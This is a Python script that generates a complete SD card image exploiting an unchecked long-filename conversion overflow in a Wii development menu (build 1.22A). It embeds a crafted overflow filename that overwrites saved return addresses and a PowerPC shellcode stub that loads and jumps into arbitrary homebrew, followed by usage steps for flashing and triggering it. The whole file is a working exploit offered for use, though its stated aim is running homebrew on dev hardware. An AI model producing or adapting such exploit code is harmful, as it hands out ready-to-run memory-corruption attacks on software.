#!/usr/bin/env python3
"""
writin_dirdy_122a_build.py  --  portable, from-scratch SD-image builder for the
diag/dev-menu 1.22A (bootird) SD-restore exploit on NDEV/RVT hardware.

  * No base image required -- generates the whole FAT32 card image itself.
  * No binaries embedded in this script.  The stage-1 stub is carried as a
    PowerPC word list (STUB_WORDS, disassembled in the comment beside it), the
    same way the 1.10 builder carries its trampoline -- it is source, not a blob.
  * --save-id picks the save directory name the menu lists (not just RABA).
  * --elf drops in any homebrew: pass a PPC ELF (converted to DOL here) or a
    ready-made DOL.  It is shipped to the card as A:/BOOT.DOL.

Usage:
    python3 writin_dirdy_122a_build.py --elf myhomebrew.elf -o card.img
    python3 writin_dirdy_122a_build.py --elf boot.dol --save-id ZELD -o card.img

Then flash card.img to an SD card (dd / Win32DiskImager -- the WHOLE image),
power-cycle the NDEV, reset+Z into the dev menu, SD menu -> title list (Y) ->
select your save -> A -> "Overwrite OK?" -> A.  The stub loads A:/BOOT.DOL.

----------------------------------------------------------------------------
HOW THE EXPLOIT WORKS  (build 1.22A / bootird, every address hardware-verified)

1. THE BUG.  Identical class to 1.10.  The menu's SD-restore path walks the
   selected save directory and converts each entry's FAT long filename
   (UTF-16LE) to CP932 (Shift-JIS) into a fixed stack buffer WITH NO LENGTH
   CHECK.  One entry ("L01" inside the save) carries a 130-byte CP932 long
   filename; converting it overflows the frame and overwrites two saved return
   addresses (at byte offsets 92 and 124 of the name), both set to 0x814EEEC0.

2. WHERE 0x814EEEC0 POINTS.  Not menu code -- it is +0x40 inside the FAT
   driver's root-directory block cache (0x814EEE80), which still holds the
   card's ROOT sector (the restore just enumerated root to find the save).  We
   plant our PPC stub at offset +0x40 of the root sector, so it lives at
   0x814EEEC0 in that cache.  When the smashed return address pops, the CPU
   runs our stub.  (Root enumeration finds the save at +0x00 and BOOT.DOL at
   +0x20 before it reaches the stub bytes; the proven image uses this exact
   layout.)

3. STAGE-1 STUB.  Raw PPC (never touches the CP932 converter).  Unlike 1.10 it
   needs no staged blob and no savezelda: it calls the menu's OWN file I/O --
   fopen(READ=0x81371080) on "A:/boot.dol", fread(0x813710b0) in 0x4000-byte
   chunks into MEM1 staging at 0x81740000 (cap 0x817C0000, 512 KiB) -- then
   parses the DOL in place (up to 7 text + 11 data sections: file-offset @0x00,
   load-addr @0x48, size @0x90), zeroes BSS, flushes dcache/icache over each
   copied section, and jumps to the DOL entry (@0xE0).  A debug line
   ("JUMP %x %x" via 0x81343760) and a "LOADFAIL" path are the menu's own
   OSReport; harmless whether or not serial is attached.

4. SAVE STRUCTURE.  The save dir (default RABA) contains '.', '..', two decoy
   subdirs, then the 10 LFN entries + short entry "L01" carrying the 130-byte
   overflow name.  The overflow fires while converting L01's name, so the save's
   deeper contents are never needed (the subdirs are left empty here).  The
   save NAME is independent of the overflow -- change it freely with --save-id.
   The name's filler is plain 'A' padding: no cosmetic marker.

Build-specific: every address above is build 1.22A / bootird.  Does nothing on
retail Wii or any other menu revision.  Flashing erases the whole SD card.

HOMEBREW SIZE.  The stub stages the DOL FILE into a 512 KiB MEM1 window, so the
DOL must be <= 512 KiB (its sections then load to wherever the DOL links them).
A PPC ELF passed to --elf is converted here with the standard elf2dol mapping.
----------------------------------------------------------------------------
"""
import struct, argparse, hashlib, sys
from pathlib import Path

# ----- geometry (matches the proven image exactly) --------------------------
SECTOR     = 512
PART_START = 2048
TOTSEC32   = 262144                 # partition sectors (128 MiB)
RSVD, NFATS, FATSZ, SPC, DATA_SEC = 32, 2, 2032, 1, 4096
IMG_SECTORS = PART_START + TOTSEC32

# ----- exploit constants (build 1.22A / bootird) ----------------------------
STUB_OFF    = 0x40
BLOCK_CACHE = 0x814EEE80
STUB_BASE   = BLOCK_CACHE + STUB_OFF           # 0x814EEEC0
STAGE       = 0x81740000
CAP         = 0x817C0000
STAGING_LIMIT = CAP - STAGE                    # 0x80000 = 512 KiB
# menu routines the stub calls (baked into STUB_WORDS): fopen 0x81371080,
# fread 0x813710b0, OSReport 0x81343760.
RABA_CLUS, L01_CLUS, D1_CLUS, D2_CLUS = 3, 31, 32, 33

# ----- DOL / ELF -------------------------------------------------------------
DOL_TEXT, DOL_DATA, DOL_HEADER, PF_X = 7, 11, 0x100, 0x1

# ----- stage-1 stub ----------------------------------------------------------
# 74 PowerPC words, lifted verbatim from the hardware-proven 1.22A restore stub
# and placed at root +0x40 (= 0x814EEEC0).  Carried as source, not a binary.
# Disassembly (abbreviated):
#   lis r3,0x814F; addi r3,r3,-0x1018   -> r3 = "A:/boot.dol"  (0x814EEFE8)
#   lis r4,0x814F; addi r4,r4,-0x1008   -> r4 = "r"            (0x814EEFF8)
#   bl   0x81371080                     -> fopen; r3==0 -> LOADFAIL
#   read loop: bl 0x813710b0 (fread 0x4000) into 0x81740000.. until short read
#   DOL loader: 18 section slots (off@0x00, addr@0x48, size@0x90) -> memcpy;
#               bss (addr@0xD8, size@0xDC) zeroed; dcbst/icbi flush; entry@0xE0
#   sync; isync; mtlr entry; blr                      -> jump into homebrew
#   (fall-through: lis/addi "JUMP %x %x"; bl 0x81343760; b .  -- debug only)
STUB_WORDS = [
    0x3c60814f, 0x3863efe8, 0x3c80814f, 0x3884eff8, 0x4be821b1, 0x2c030000,
    0x418200fc, 0x7c7a1b78, 0x3f608174, 0x3ba04000, 0x3f80817c, 0x7f63db78,
    0x38800001, 0x7fa5eb78, 0x7f46d378, 0x4be821b5, 0x7f7b1a14, 0x7c03e840,
    0x40820010, 0x7c1be040, 0x40800008, 0x4bffffd8, 0x3fe08174, 0x83df00e0,
    0x3c60814f, 0x3863f008, 0x7fc4f378, 0x7cbfd850, 0x4be54831, 0x3b200000,
    0x2c190012, 0x40800064, 0x5738103a, 0x7effc214, 0x82d70000, 0x82b70048,
    0x82970090, 0x2c140000, 0x41820040, 0x7ed6fa14, 0x3a600000, 0x7c13a000,
    0x40800014, 0x7e5698ae, 0x7e5599ae, 0x3a730001, 0x4bffffec, 0x3a600000,
    0x7c13a000, 0x40800014, 0x7c1598ac, 0x7c159fac, 0x3a730020, 0x4bffffec,
    0x3b390001, 0x4bffff9c, 0x82bf00d8, 0x829f00dc, 0x3a400000, 0x3a600000,
    0x7c13a000, 0x40800010, 0x7e5599ae, 0x3a730001, 0x4bfffff0, 0x7c0004ac,
    0x4c00012c, 0x7fc803a6, 0x4e800020, 0x3c60814f, 0x3863effc, 0x4be54785,
    0x48000000, 0x00000000,
]
STUB_CODE = b''.join(struct.pack('>I', w) for w in STUB_WORDS)
assert len(STUB_CODE) == 0x128                       # +0x40 .. +0x168

def build_strings():
    """The stub's string block, placed at root +0x168 (= 0x814EEFE8).
    Addresses are absolute into the cached root sector, so the offsets are
    fixed: path @+0x168, fopen mode @+0x178, LOADFAIL @+0x17C, JUMP @+0x188."""
    reg = bytearray(SECTOR - 0x168)                  # +0x168 .. +0x200
    def put(abs_off, data): reg[abs_off-0x168:abs_off-0x168+len(data)] = data
    put(0x168, b'A:/boot.dol\x00')
    put(0x178, b'r\x00')
    put(0x17C, b'LOADFAIL\r\n\x00')
    put(0x188, b'JUMP %x %x\r\n\x00')
    return bytes(reg)

def build_root_stub():
    """Everything the root sector holds from +0x40 to the end (stub + strings)."""
    block = STUB_CODE + build_strings()
    assert len(block) == SECTOR - STUB_OFF
    return block

# ----- FAT32 reserved structures (generated, byte-for-byte as the proven image) -
def build_mbr():
    s=bytearray(SECTOR)
    pe=bytearray(16)
    pe[0]=0x00; pe[1:4]=bytes.fromhex('feffff'); pe[4]=0x0C; pe[5:8]=bytes.fromhex('feffff')
    struct.pack_into('<I',pe,8,PART_START); struct.pack_into('<I',pe,12,TOTSEC32)
    s[0x1BE:0x1CE]=pe; s[0x1FE:0x200]=b'\x55\xaa'; return bytes(s)

def build_bpb():
    s=bytearray(SECTOR)
    s[0:3]=bytes.fromhex('eb5a90'); s[3:11]=b'MSWIN4.1'
    struct.pack_into('<H',s,0x0B,SECTOR); s[0x0D]=SPC
    struct.pack_into('<H',s,0x0E,RSVD); s[0x10]=NFATS; s[0x15]=0xF8
    struct.pack_into('<H',s,0x18,9); struct.pack_into('<H',s,0x1A,2)
    struct.pack_into('<I',s,0x1C,PART_START)       # hidden sectors
    struct.pack_into('<I',s,0x20,TOTSEC32)
    struct.pack_into('<I',s,0x24,FATSZ)
    struct.pack_into('<I',s,0x2C,2)                # root cluster
    struct.pack_into('<H',s,0x30,1); struct.pack_into('<H',s,0x32,6)
    s[0x40]=0x80; s[0x42]=0x29
    struct.pack_into('<I',s,0x43,0x1a053106)       # volume id
    s[0x47:0x50]=b'DOLPHINSD'; s[0x52:0x5A]=b'FAT32   '   # label NUL-padded; fs type
    s[0x1FE:0x200]=b'\x55\xaa'; return bytes(s)

def build_fsinfo():
    s=bytearray(SECTOR)
    struct.pack_into('<I',s,0x000,0x41615252)
    struct.pack_into('<I',s,0x1E4,0x61417272)
    struct.pack_into('<I',s,0x1E8,258048)          # free count (unmaintained, as original)
    struct.pack_into('<I',s,0x1EC,3)               # next free hint
    struct.pack_into('<I',s,0x1FC,0xAA550000); return bytes(s)

def build_reserved():
    r=bytearray(RSVD*SECTOR)
    bpb=build_bpb(); fsi=build_fsinfo()
    r[0:SECTOR]=bpb; r[SECTOR:2*SECTOR]=fsi          # BPB + FSInfo
    r[6*SECTOR:7*SECTOR]=bpb; r[7*SECTOR:8*SECTOR]=fsi  # backups
    return bytes(r)

# ----- FAT dirents + LFN -----------------------------------------------------
def dirent(name11,attr,clus,size):
    e=bytearray(32); e[0:11]=name11; e[11]=attr
    e[0x14:0x16]=struct.pack('<H',(clus>>16)&0xFFFF)
    e[0x1A:0x1C]=struct.pack('<H',clus&0xFFFF)
    e[0x1C:0x20]=struct.pack('<I',size); return bytes(e)

def lfn_cksum(name11):
    s=0
    for ch in name11: s=(((s&1)<<7)+(s>>1)+ch)&0xFF
    return s

LFN_POS = (1,3,5,7,9,14,16,18,20,22,24,28,30)

def overflow_stream():
    s=bytearray(b'A'*130)
    s[0]=0x2F
    struct.pack_into('>I',s,92,STUB_BASE)
    struct.pack_into('>I',s,124,STUB_BASE)
    s[128]=0x2F; s[129]=0x41
    s=bytes(s)
    assert s.decode('cp932').encode('cp932')==s, "overflow name must round-trip CP932"
    assert 0x00 not in s and 0x80 not in s and 0xA0 not in s
    return s

def build_cluster3():
    """RABA dir sector: '.', '..', D1, D2, 10 LFN entries + L01 short entry."""
    stream = overflow_stream()
    uni = stream.decode('cp932')
    units = [ord(c) for c in uni] + [0x0000]
    units += [0xFFFF]*(130-len(units))
    short = b'L01        '
    ck = lfn_cksum(short)
    sec = bytearray(SECTOR)
    sec[0x00:0x20] = dirent(b'.          ',0x10,RABA_CLUS,0)
    sec[0x20:0x40] = dirent(b'..         ',0x10,2,0)
    sec[0x40:0x60] = dirent(b'D1         ',0x10,D1_CLUS,0)
    sec[0x60:0x80] = dirent(b'D2         ',0x10,D2_CLUS,0)
    NENT=10
    for seq in range(1,NENT+1):
        e=bytearray(32)
        e[0]=seq|(0x40 if seq==NENT else 0)
        e[11]=0x0F; e[12]=0; e[13]=ck
        chunk=units[(seq-1)*13:seq*13]
        for pp,u in zip(LFN_POS,chunk): struct.pack_into('<H',e,pp,u)
        off=0x80+(NENT-seq)*0x20          # highest seq first, physically
        sec[off:off+32]=e
    sec[0x1C0:0x1E0]=dirent(short,0x10,L01_CLUS,0)   # short entry the LFNs name
    return bytes(sec)

def empty_dir(self_clus):
    sec=bytearray(SECTOR)
    sec[0x00:0x20]=dirent(b'.          ',0x10,self_clus,0)
    sec[0x20:0x40]=dirent(b'..         ',0x10,RABA_CLUS,0)
    return bytes(sec)

# ----- ELF -> DOL (standard elf2dol mapping) --------------------------------
def elf_to_dol(elf):
    if not (elf[:4]==b'\x7fELF' and elf[4]==1 and elf[5]==2):
        sys.exit("--elf is not an ELF32 big-endian (PPC) file")
    e_entry=struct.unpack_from('>I',elf,24)[0]
    e_phoff=struct.unpack_from('>I',elf,28)[0]
    e_phentsize=struct.unpack_from('>H',elf,42)[0]
    e_phnum=struct.unpack_from('>H',elf,44)[0]
    text,data=[],[]; bss_lo=bss_hi=None
    for i in range(e_phnum):
        o=e_phoff+i*e_phentsize
        if struct.unpack_from('>I',elf,o)[0]!=1: continue      # PT_LOAD only
        p_off  =struct.unpack_from('>I',elf,o+4)[0]
        p_vaddr=struct.unpack_from('>I',elf,o+8)[0]
        p_filesz=struct.unpack_from('>I',elf,o+16)[0]
        p_memsz =struct.unpack_from('>I',elf,o+20)[0]
        p_flags =struct.unpack_from('>I',elf,o+24)[0]
        if p_filesz>0:
            (text if (p_flags&PF_X) else data).append([p_vaddr,elf[p_off:p_off+p_filesz]])
        if p_memsz>p_filesz:
            lo,hi=p_vaddr+p_filesz,p_vaddr+p_memsz
            bss_lo=lo if bss_lo is None else min(bss_lo,lo)
            bss_hi=hi if bss_hi is None else max(bss_hi,hi)
    if not text and not data: sys.exit("--elf has no loadable (PT_LOAD) segments")
    if len(text)>DOL_TEXT: sys.exit("ELF has %d code segments > DOL's %d text slots"%(len(text),DOL_TEXT))
    if len(data)>DOL_DATA: sys.exit("ELF has %d data segments > DOL's %d data slots"%(len(data),DOL_DATA))
    header=bytearray(DOL_HEADER); body=bytearray()
    def place(secs,off_f,addr_f,size_f):
        for i,(addr,seg) in enumerate(secs):
            body.extend(b'\x00'*((-len(body))%0x20))
            struct.pack_into('>I',header,off_f +i*4,DOL_HEADER+len(body))
            struct.pack_into('>I',header,addr_f+i*4,addr)
            struct.pack_into('>I',header,size_f+i*4,len(seg))
            body.extend(seg)
    place(text,0x00,0x48,0x90); place(data,0x1C,0x64,0xAC)
    if bss_lo is not None:
        struct.pack_into('>I',header,0xD8,bss_lo); struct.pack_into('>I',header,0xDC,bss_hi-bss_lo)
    struct.pack_into('>I',header,0xE0,e_entry)
    return bytes(header)+bytes(body)

def load_homebrew(path):
    raw=Path(path).read_bytes()
    if raw[:4]==b'\x7fELF':
        dol=elf_to_dol(raw); src="ELF -> DOL"
    else:
        dol=raw; src="DOL (used as-is)"
    if len(dol)>STAGING_LIMIT:
        sys.exit("homebrew DOL is %d bytes; the stub stages into %d bytes (512 KiB). "
                 "Shrink it or strip sections." % (len(dol),STAGING_LIMIT))
    return dol,src

# ----- main ------------------------------------------------------------------
def clus_off(n): return PART_START*SECTOR + (DATA_SEC+n-2)*SECTOR

def main():
    ap=argparse.ArgumentParser(description="Portable writin'dirdy SD image builder (diag 1.22A / bootird).")
    ap.add_argument('--elf',required=True,help='homebrew to boot: a PPC ELF (converted to DOL) or a ready DOL (shipped as A:/BOOT.DOL)')
    ap.add_argument('--save-id',default='RABA',help='save directory name the menu lists (1-8 chars, default RABA)')
    ap.add_argument('-o','--out',default='writin_dirdy_122a_card.img',help='output image path')
    a=ap.parse_args()

    sid=a.save_id.upper().encode('ascii','replace')
    if not (1<=len(sid)<=8) or any(c in b' \x00' for c in sid):
        sys.exit("save-id must be 1-8 non-space ASCII chars")
    name11=sid.ljust(8,b' ')[:8]+b'   '

    dol,src=load_homebrew(a.elf)

    img=bytearray(IMG_SECTORS*SECTOR)
    img[0:SECTOR]=build_mbr()
    img[PART_START*SECTOR:PART_START*SECTOR+RSVD*SECTOR]=build_reserved()

    # ---- place BOOT.DOL as a normal file (stub opens it by name) ----
    dol_clusters=(len(dol)+SECTOR-1)//SECTOR
    dol_start=82
    last_clus=2+(TOTSEC32-DATA_SEC)-1
    if dol_start+dol_clusters-1>last_clus:
        sys.exit("homebrew too large for the image")

    # ---- FAT (two copies) ----
    fat=bytearray(FATSZ*SECTOR)
    def setfat(cl,val): struct.pack_into('<I',fat,cl*4,val&0x0FFFFFFF)
    setfat(0,0x0FFFFFF8); setfat(1,0x0FFFFFFF)
    for c in (2,RABA_CLUS,L01_CLUS,D1_CLUS,D2_CLUS): setfat(c,0x0FFFFFFF)
    for i in range(dol_clusters):
        setfat(dol_start+i, (dol_start+i+1) if i<dol_clusters-1 else 0x0FFFFFFF)
    for n in range(NFATS):
        o=(PART_START+RSVD+n*FATSZ)*SECTOR
        img[o:o+len(fat)]=fat

    # ---- root cluster: save dir @+0x00, BOOT.DOL @+0x20, stub @+0x40 ----
    r=clus_off(2)
    img[r:r+32]       = dirent(name11,0x10,RABA_CLUS,0)
    img[r+32:r+64]    = dirent(b'BOOT    DOL',0x20,dol_start,len(dol))
    img[r+STUB_OFF:r+SECTOR] = build_root_stub()     # stub + strings fill to end of sector

    # ---- save directory + its (empty) decoy subdirs ----
    c3=build_cluster3()
    img[clus_off(RABA_CLUS):clus_off(RABA_CLUS)+SECTOR]=c3
    for cn in (L01_CLUS,D1_CLUS,D2_CLUS):
        img[clus_off(cn):clus_off(cn)+SECTOR]=empty_dir(cn)

    # ---- BOOT.DOL payload ----
    for i in range(dol_clusters):
        o=clus_off(dol_start+i)
        img[o:o+SECTOR]=dol[i*SECTOR:(i+1)*SECTOR].ljust(SECTOR,b'\x00')

    # ---- self-verification ----
    assert img[r:r+11]==name11
    assert img[r+32:r+43]==b'BOOT    DOL'
    assert struct.unpack_from('>I',img,r+STUB_OFF)[0]==STUB_WORDS[0]
    assert struct.unpack_from('>I',overflow_stream(),92)[0]==STUB_BASE
    assert struct.unpack_from('>I',overflow_stream(),124)[0]==STUB_BASE
    # strings landed where the stub's absolute loads expect them
    assert img[r+0x168:r+0x173]==b'A:/boot.dol'
    assert img[r+0x17C:r+0x184]==b'LOADFAIL'
    Path(a.out).write_bytes(img)
    print("wrote %s  (%d bytes)" % (a.out,len(img)))
    print("  save id   : %s  -> directory '%s'" % (sid.decode(), name11.decode().rstrip()))
    print("  homebrew  : %s  (%s, %d bytes, %d clusters @ cluster %d)" % (a.elf,src,len(dol),dol_clusters,dol_start))
    print("  stub @ 0x%08X  (root +0x40), stages A:/BOOT.DOL into 0x%08X (<=512 KiB)" % (STUB_BASE,STAGE))
    print("Flash the whole image to SD, power-cycle, reset+Z, SD menu -> title list -> '%s' -> A -> A." % sid.decode())

if __name__=='__main__':
    main()
